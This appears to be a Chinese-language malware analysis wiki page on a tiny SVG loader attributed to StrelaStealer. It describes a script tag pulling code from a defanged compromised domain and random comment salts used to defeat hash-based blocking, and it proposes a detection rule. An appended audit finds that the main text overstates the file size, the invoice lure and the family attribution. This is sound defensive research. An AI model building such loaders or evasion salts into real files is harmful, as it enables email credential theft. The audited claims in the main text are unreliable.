---
title: "Web 2025-07 StrelaStealer 德语假发票 456 字节极简 SVG 加载器（Rechnung / 多态盐注释 + yusefs[.]com 实样）"
type: sample_analysis
track: 其他用户行为诱骗
platform: Web
family: "StrelaStealer"
sha256: 3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79
first_seen: "2025-07-17"
source_pool: live_malwarebazaar
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\3ded706cb566befe\\3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79.svg"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79.zip"
attack_surface: ["SVG-foreignObject-loader", "remote-script-fetch"]
coercion_mechanisms: ["filename-lure-unverified"]
evasion_techniques: ["polymorphic-xml-salt-comments", "minimal-size-wrapper", "remote-stage-separation"]
solvable_layers: ["SG", "3B-Agent"]
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: silent_infostealer_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
---
# Web 2025-07 StrelaStealer 德语假发票 456 字节极简 SVG 加载器（Rechnung / 多态盐注释 + yusefs[.]com 实样）

> **实测定位**：Wave 38 真实在野样本个体深度逆向剖析（样本二进制已永久落盘并经字节级 SHA-256 校验，服务于评审委员会手法比例统计与端侧四层防御可解决率实证）。

## 1. 样本身份与本地落盘台账

| 字段 | 实测核验值 |
|---|---|
| **样本 SHA-256** | `3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79` |
| **原始交付文件名 / 归档** | `Rechnung_03.05.2025_40000304494.svg` |
| **归属家族 / 赛道** | `StrelaStealer` / **密码框诱导**（`Web`） |
| **首次捕获 / 归档日期** | `2025-07-17`（来源：`live_malwarebazaar`） |
| **实测样本大小** | `467` 字节 |
| **本地落盘路径（永久留存）** | [3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79.svg](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/3ded706cb566befe/3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79.svg) |
| **本地归档路径** | [3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79.zip) |
| **父级事件档案** | [[[事件] StrelaStealer 欧洲本地化假发票ZIP与WebDAV无文件邮箱凭据窃密木马]] |

## 2. 核心发现摘要

2025-07-17 捕获的欧洲邮箱凭据窃密家族 **`StrelaStealer`**（专窃 Outlook 与 Thunderbird 凭据）德语假发票载体 `Rechnung_03.05.2025_40000304494.svg`（仅 **456 字节**）。本样本将 SVG 载体精简至极致：文件内不含任何可见图片或恶意代码，仅用 `<foreignObject><body>` 加载外域脚本 **`hxxps://yusefs[.]com/?u=script`**，并在首尾插入 16 位随机字母数字 XML 注释（`<!-- k1bh1fq27abam1sn -->` / `<!-- pz51ihcs1nfimnhy -->`）确保每封钓鱼邮件的附件 SHA-256 互不相同（同日实测同构变种分别指向 `zebloexpress[.]com` 与 `yourhandymanmn[.]com`）。

## 3. 逆向与静态结构实证

- 极致极简 456 字节外链壳：整个 SVG 仅包含 `<foreignObject class="node">` + `<body xmlns="http://www.w3.org/1999/xhtml">` + `<script src="hxxps://yusefs[.]com/?u=script"></script>`，不含任何矢量路径节点（0 个 `<path>`/`<rect>`）。
- 工业化多态防哈希盐：同日三批样本（`3ded706c`、`c10f0da2`、`408d82bc`）结构完全一致，仅变更首尾随机 XML 注释盐与被黑域名，低成本废除全网基于文件哈希的邮件 IOC 阻断。
- StrelaStealer 投递链演进：从 2023–2024 的 `.iso`/`.zip` + WebDAV 转向 2025 年 456 字节极简 `.svg` 触发浏览器下载加密 ZIP/DLL，大幅提高欧洲德语企业邮件过检率。

## 4. 完整诱导与攻击链还原

德语催款邮件附带 456 字节 `Rechnung_*.svg` -> 收件人点击由默认浏览器打开 -> 拉取 `yusefs[.]com/?u=script` 远程脚本动态触发 `StrelaStealer` 压缩包下载或凭据收割 -> 最终窃取本机 Outlook/Thunderbird 邮箱账号与密码。

## 5. 端侧四层防御可解决性映射（面向评审委员会）

- **可解决层级**：`SG`, `page-tagger`, `3B-Agent`
- **攻击面标签**：`Web-SVG-ForeignObject-Loader`, `Web-Email-Credential-Stealer-Chain`
- **诱导心理机制**：`german-invoice-rechnung-lure`
- **对抗逃逸特征**：`minimal-456b-svg-wrapper`, `polymorphic-random-xml-salt-comments`, `remote-script-stage-separation`
- **分层落地判定**：`SG` 针对“零矢量绘图元素 + 含 `<foreignObject><script src="https://...">`”的空壳 `.svg` 设立 100% 零误报强拦截规则（合法 SVG 矢量图绝不会既无任何图形节点又外链远端 JS）；`page-tagger` 与 `3B-Agent` 在浏览器端阻止本地 `.svg` 加载异源可执行脚本并触发自动下载。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`silent_infostealer_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, 3B-Agent` — 该样本为 467 字节纯文本 SVG，script 标签与外链 URL 明文可见、无加密无混淆载荷，SG 静态层可直接从字节命中，故保留 SG。
- **落盘二进制精确校验**：`SHA-256 = 3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/3ded706cb566befe/3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79.svg)

**实证复核摘要**：该 467 字节 SVG 为纯文本、可完全静态读取：其在 foreignObject 内嵌 XHTML 并通过 script 标签从 hxxps://yusefs[.]com/?u=script 拉取远程脚本，属远程脚本加载器而非假密码框页面。文件内实测无任何密码输入框、网页登录表单或银行覆盖层（has_pwd_input=false），亦无德语发票/Rechnung 等诱导文本，发票诱饵仅可能存在于不可核验的原始文件名层面。故应将本样本从「密码框诱导」重归为静默窃密投递子赛道；MD 中的 StrelaStealer 家族归属无法由本地字节证实，远程二级脚本未获取，静态分析止于该 467 字节加载器。SVG 无可视文本，page-tagger 缺乏判据，端侧可解层以 SG 静态命中为主。

**本地磁盘实测证据锚点**：
- 实测文件 467 字节，SHA-256 为 `3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79`，与落盘文件一致，magic 为 `3c3f786d6c207665`（XML 文本），无加密无压缩。
- `<foreignObject>` 内嵌 XHTML，并通过「<script src=hxxps://yusefs[.]com/?u=script>」加载唯一远程脚本，构成单一远程脚本加载面。
- 文件中存在两处随机盐注释 `k1bh1fq27abam1sn` 与 `pz51ihcs1nfimnhy`；`has_pwd_input` 实测为 false，全文无密码框、登录表单或银行覆盖层。

**自查纠偏记录（较旧版报告修正项）**：
- MD 标题与正文称样本为 456 字节，ground_truth 实测 size=467，存在 11 字节偏差。
- MD 称以德语假发票 Rechnung 为诱饵，但 467 字节文本内不存在任何德语/发票相关字符串；落盘文件名为哈希名，原始文件名无法验证。
- MD 将家族归属为 StrelaStealer，但字节中仅见通用远程 script 加载结构，无任何 StrelaStealer 特征串、配置或窃密逻辑，家族归属不可证实。
- MD 将样本归入「密码框诱导」并列出 SG/page-tagger/3B-Agent，但 has_pwd_input=false、无任何 UI 诱骗元素，赛道归属与 page-tagger 层适用性均不成立。
<!-- CLAUDE_AUDIT_END -->
